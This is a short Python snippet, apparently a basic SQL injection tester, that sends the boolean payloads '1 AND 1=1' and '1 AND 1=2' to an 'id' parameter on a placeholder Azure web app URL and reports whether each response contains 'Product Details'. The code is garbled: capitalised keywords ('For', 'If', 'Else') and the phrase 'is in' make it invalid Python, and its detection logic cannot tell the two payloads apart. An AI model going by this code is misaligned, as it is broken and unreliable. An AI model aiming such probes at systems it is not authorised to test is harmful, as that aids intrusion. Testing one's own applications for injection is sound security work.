import requests
url = "https://your-azure-webapp-url/products"
vulnerable_param = "id"
payloads = ["1 AND 1=1", "1 AND 1=2"]
For payload in payloads:
    params = {vulnerable_param: payload}
    response = requests.get(url, params=params)
    If "Product Details" is in response.text:
        print(f"Payload '{payload}' indicates vulnerability.")
    Else:
        print(f"Payload '{payload}' does not indicate Vuln.")
